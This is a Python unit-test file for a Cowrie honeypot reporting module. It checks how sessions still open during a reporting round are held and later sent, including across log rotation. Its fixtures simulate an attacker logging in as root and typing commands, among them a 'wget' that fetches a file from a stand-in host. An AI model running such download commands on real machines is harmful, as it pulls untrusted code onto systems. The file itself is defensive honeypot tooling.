"""
The cowrie modul and sessions that are still going on when a round runs:
they wait until cowrie has logged their end, also across a rotation of the
log. Run through the real modul, see tests/test_counters.py for the harness.

    python3 -m unittest tests.test_cowrie_open_sessions -v
    DEBUG=1 python3 -m unittest tests.test_cowrie_open_sessions -v
"""

import importlib
import json
import os
import unittest
from datetime import datetime, timedelta, timezone
from unittest import mock

from tests.test_counters import Harness, debug


def stamp(seconds_ago):
    """ a timestamp as cowrie writes it """
    return (datetime.now(timezone.utc) - timedelta(seconds=seconds_ago)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def event(sid, eventid, seconds_ago, **fields):
    return json.dumps(dict({"session": sid, "eventid": eventid, "timestamp": stamp(seconds_ago), "src_ip": "198.51.100.7", "sensor": "sensor"}, **fields)) + "\n"


def start(sid, seconds_ago, port=23):
    return [
        event(sid, "cowrie.session.connect", seconds_ago, src_port=40123, dst_ip="192.0.2.10", dst_port=port, protocol="telnet"),
        event(sid, "cowrie.login.success", seconds_ago - 1, username="root", password="hunter2"),
    ]


def command(sid, text, seconds_ago):
    return [event(sid, "cowrie.command.input", seconds_ago, input=text)]


def close(sid, seconds_ago):
    return [event(sid, "cowrie.session.closed", seconds_ago, duration=20.0)]


class OpenSessions(Harness):
    def setUp(self):
        super().setUp()
        self.alerts = {}
        self.modul = importlib.import_module("honeypots.cowrie")

        def keep(alert):
            for node in alert.esm.xpath("//Alert"):
                data = {d.get("meaning"): d.text for d in node.xpath("AdditionalData")}
                data["source"] = (node.xpath("Source/text()")[0], node.xpath("Source/@port")[0])
                data["target"] = (node.xpath("Target/text()")[0], node.xpath("Target/@port")[0])
                self.alerts.setdefault(data["sessionid"], []).append(data)

        self.on_send = keep

    def round(self):
        sent = self.run_cowrie()
        kept = self.kept()
        debug(f"round sent {sent}, cowrie.open holds {sorted(kept)}")
        return sent

    def kept(self):
        path = os.path.join(self.home, "cowrie.open")
        return json.loads(self.read("cowrie.open")) if os.path.isfile(path) else {}

    def rotate(self, lines=()):
        """ what logrotate leaves: a new, short cowrie.json """
        with open(self.log, "w") as f:
            f.writelines(lines)

    def test_a_session_waits_for_its_end_and_is_sent_once_with_everything(self):
        """ A loader's session of 25 seconds, a round of ewsposter in the middle of it. """
        self.append(start("aaaa00000001", 20) + command("aaaa00000001", "enable", 18))
        self.assertEqual(self.round(), [], "still open: nothing to send yet")
        self.assertNotIn("aaaa00000001", self.sessions_file() if os.path.isfile(os.path.join(self.home, "cowrie.session")) else [])
        self.append(command("aaaa00000001", "wget http://203.0.113.9/i", 5) + close("aaaa00000001", 1))
        self.assertEqual(self.round(), ["aaaa00000001"])
        alert = self.alerts["aaaa00000001"][0]
        debug("alert:", alert)
        self.assertEqual(alert["input"], "['enable', 'wget http://203.0.113.9/i']", "the command typed after the first round is there")
        self.assertIn("endtimetime", alert)
        self.assertEqual(self.round(), [])
        self.assertEqual(len(self.alerts["aaaa00000001"]), 1)

    def test_closed_sessions_next_to_an_open_one_are_not_held_back(self):
        self.append(start("aaaa00000001", 30) + start("bbbb00000002", 25) + close("bbbb00000002", 24) + command("aaaa00000001", "id", 3))
        self.assertEqual(self.round(), ["bbbb00000002"])
        self.append(close("aaaa00000001", 0))
        self.assertEqual(self.round(), ["aaaa00000001"])

    def test_a_session_that_never_ends_in_the_log_is_sent_when_it_has_been_silent_long_enough(self):
        """ cowrie was killed: no cowrie.session.closed will ever come. """
        self.append(start("cccc00000003", 700) + command("cccc00000003", "uname -a", 650))
        self.assertEqual(self.round(), ["cccc00000003"])
        self.assertEqual(self.alerts["cccc00000003"][0]["input"], "['uname -a']")
        self.assertNotIn("endtimetime", self.alerts["cccc00000003"][0])

    def test_a_long_session_that_is_still_busy_keeps_waiting(self):
        self.append(start("dddd00000004", 3000) + command("dddd00000004", "sleep 1", 30))
        self.assertEqual(self.round(), [], "began 50 minutes ago, last heard of 30 seconds ago")

    def test_timestamp_that_cannot_be_read_does_not_hold_a_session_back(self):
        """ sessionOpen() must never keep a session back for ever: when in doubt it is sent, as before. """
        self.assertIsNone(self.modul.sessionSilent({"timestamp_last": "12/11/2026 09:00"}))
        self.assertFalse(self.modul.sessionOpen({"timestamp_last": "12/11/2026 09:00"}))
        self.assertFalse(self.modul.sessionOpen({}))
        self.assertTrue(self.modul.sessionOpen({"timestamp_last": stamp(5)}))
        self.assertFalse(self.modul.sessionOpen({"timestamp_last": stamp(5), "timestamp_close": stamp(1)}))
        self.assertFalse(self.modul.sessionOpen({"timestamp_last": stamp(self.modul.OPEN_SESSION_WAIT + 5)}))
        self.assertTrue(self.modul.sessionOpen({"timestamp_last": stamp(5)[:-1]}), "no zone given: UTC, as cowrie logs")

    def test_session_open_across_a_log_rotation_is_sent_whole(self):
        """
        Its first entries, with the addresses and ports, are in the log that
        was rotated away; the new log has only what came after.
        """
        self.append(start("ffff00000006", 40) + command("ffff00000006", "enable", 38))
        self.assertEqual(self.round(), [])
        self.assertIn("ffff00000006", self.kept())
        self.rotate(command("ffff00000006", "cat /proc/cpuinfo", 10))
        self.assertEqual(self.round(), [], "rotated, still open")
        self.assertEqual(self.round(), [], "and again: the same new log is read from its first line every round")
        self.append(close("ffff00000006", 2) + start("abab00000007", 2) + close("abab00000007", 1))
        self.assertEqual(sorted(self.round()), ["abab00000007", "ffff00000006"])
        alert = self.alerts["ffff00000006"][0]
        debug("alert:", alert)
        self.assertEqual(alert["input"], "['enable', 'cat /proc/cpuinfo']", "each command once, those of the old log first")
        self.assertEqual((alert["source"], alert["target"]), (("198.51.100.7", "40123"), ("203.0.113.1", "23")),
                         "the private target address is reported as the external one, as for any session")
        self.assertEqual(alert["username"], "root")
        self.assertEqual(self.kept(), {})
        self.assertEqual(self.round(), [])
        self.assertEqual(len(self.alerts["ffff00000006"]), 1)

    def test_session_of_a_rotated_log_that_the_new_log_never_mentions_is_sent_in_the_end(self):
        self.append(start("acac00000008", 30) + command("acac00000008", "id", 28))
        self.assertEqual(self.round(), [])
        self.rotate()
        self.assertEqual(self.round(), [], "not silent for long enough yet")
        self.assertIn("acac00000008", self.kept())
        with mock.patch.object(self.modul, "OPEN_SESSION_WAIT", 10):
            self.assertEqual(self.round(), ["acac00000008"])
        self.assertEqual(self.alerts["acac00000008"][0]["input"], "['id']")
        self.assertEqual(self.kept(), {})

    def test_send_limit_does_not_lose_a_session_of_a_rotated_log(self):
        self.append(start("adad00000009", 30))
        self.assertEqual(self.round(), [])
        lines = close("adad00000009", 5)
        for number in range(120):
            sid = f"bcbc{number:08d}"
            lines = start(sid, 4) + close(sid, 3) + lines
        self.rotate(lines)
        self.ECFG["sendlimit"] = 50
        sent = []
        for _ in range(4):
            sent += self.round()
        self.assertEqual(len(sent), 121)
        self.assertEqual(len(set(sent)), 121)
        self.assertIn("adad00000009", sent)
        self.assertEqual(self.kept(), {})

    def test_state_file_that_is_a_link_stays_a_link(self):
        """ As in a container that keeps its state on a volume: cowrie.open links to a file elsewhere. """
        elsewhere = os.path.join(self.home, "volume")
        os.mkdir(elsewhere)
        os.symlink(os.path.join(elsewhere, "cowrie.open"), os.path.join(self.home, "cowrie.open"))
        self.append(start("afaf00000011", 9))
        self.assertEqual(self.run_cowrie(), [])
        self.assertTrue(os.path.islink(os.path.join(self.home, "cowrie.open")))
        with open(os.path.join(elsewhere, "cowrie.open")) as f:
            self.assertIn("afaf00000011", json.load(f))

    def test_unreadable_state_file_is_ignored(self):
        with open(os.path.join(self.home, "cowrie.open"), "w") as f:
            f.write("{ not json")
        self.append(start("aeae00000010", 9) + close("aeae00000010", 8))
        self.assertEqual(self.run_cowrie(), ["aeae00000010"])


if __name__ == "__main__":
    unittest.main(verbosity=2)
